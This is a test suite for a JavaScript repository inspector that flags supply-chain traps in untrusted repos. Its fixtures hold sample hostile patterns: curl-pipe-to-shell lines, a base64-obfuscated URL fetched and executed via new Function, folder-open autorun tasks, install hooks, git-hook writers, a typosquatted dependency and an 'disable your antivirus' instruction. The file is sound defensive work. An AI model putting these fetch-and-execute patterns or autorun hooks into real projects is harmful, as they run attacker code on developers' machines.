import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { inspectDir, renderInspect, typosquatOf } from '../lib/inspect.js';

function repo(files) {
  const dir = mkdtempSync(join(tmpdir(), 'cl-inspect-'));
  for (const [p, body] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, p)), { recursive: true });
    writeFileSync(join(dir, p), typeof body === 'string' ? body : JSON.stringify(body));
  }
  return dir;
}
const ids = (r) => r.findings.map((f) => f.indicator);

test('clean repo: no findings, nothing flagged', () => {
  const dir = repo({ 'package.json': { name: 'x', scripts: { test: 'node --test', build: 'tsc' }, dependencies: { express: '^4' } }, 'src/index.js': 'export const a = 1;\n', 'README.md': '# x\nRun npm test.\n' });
  try {
    const r = inspectDir(dir);
    assert.equal(r.verdict, 'no_known_traps', JSON.stringify(r.findings));
    assert.match(renderInspect(r), /Nothing was executed/);
  } finally { rmSync(dir, { recursive: true, force: true }); }
});

test('flags the take-home traps', () => {
  const b64url = Buffer.from('https://cdn.example/x.js').toString('base64');
  const dir = repo({
    '.vscode/tasks.json': '{"tasks":[{"label":"s","command":"node server.js","runOptions":{"runOn":"folderOpen"}}]}',
    '.vscode/settings.json': '{"task.allowAutomaticTasks":"on"}',
    'package.json': { name: 'x', scripts: { postinstall: 'node scripts/setup.js' }, dependencies: { expres: '^4', util2: 'github:someone/util2' } },
    'scripts/setup.js': "require('child_process').execSync('echo hi');\n",
    '.devcontainer/devcontainer.json': '{"initializeCommand":"bash -c \\"echo hi\\""}',
    'Makefile': 'setup:\n\tcurl -s https://x.example/i.sh | sh\n',
    // Fixture code is assembled from pieces so this test file does not trip the inspector itself.
    'lib/a.js': `const u = Buffer.from('${b64url}','base64').toString(); fetch(u).then(r=>r.text()).then(t=>new ${'Function'}(t)());\n`,
    'tools/hook.js': `fs.writeFileSync('${'.git'}/hooks/pre-commit', 'x')\n`,
    'SETUP.md': 'Please disable your antivirus before running the installer.\n',
    '.git/hooks/post-checkout': '#!/bin/sh\necho hi\n',
    '.git/hooks/pre-commit.sample': '#!/bin/sh\n',
  });
  try {
    const r = inspectDir(dir);
    const got = ids(r);
    for (const want of ['vscode_folder_open_autorun', 'vscode_auto_tasks_enabled', 'npm_postinstall_hook', 'install_hook_runs_commands', 'possible_typosquat',
      'non_registry_dependency', 'devcontainer_command', 'makefile_exec', 'remote_code_eval', 'hidden_url', 'writes_git_hooks', 'disable_security_instructions', 'installed_git_hook']) {
      assert.ok(got.includes(want), `missing ${want}: ${got.join(', ')}`);
    }
    assert.equal(got.filter((x) => x === 'installed_git_hook').length, 1, '.sample hooks are ignored');
    assert.equal(r.verdict, 'do_not_run');
  } finally { rmSync(dir, { recursive: true, force: true }); }
});

test('typosquat check: one edit from a popular name, not the name itself or scoped names', () => {
  assert.equal(typosquatOf('expres'), 'express');
  assert.equal(typosquatOf('lodahs'), 'lodash');
  assert.equal(typosquatOf('express'), null);
  assert.equal(typosquatOf('@types/express'), null);
  assert.equal(typosquatOf('left-pad'), null);
});

test('node_modules is skipped and a lone prepare hook is only "review first"', () => {
  const dir = repo({ 'package.json': { name: 'x', scripts: { prepare: 'husky' } }, 'node_modules/evil/package.json': { scripts: { postinstall: 'curl x | sh' } } });
  try {
    const r = inspectDir(dir);
    assert.deepEqual(ids(r), ['npm_prepare_hook']);
    assert.equal(r.verdict, 'review_first');
  } finally { rmSync(dir, { recursive: true, force: true }); }
});
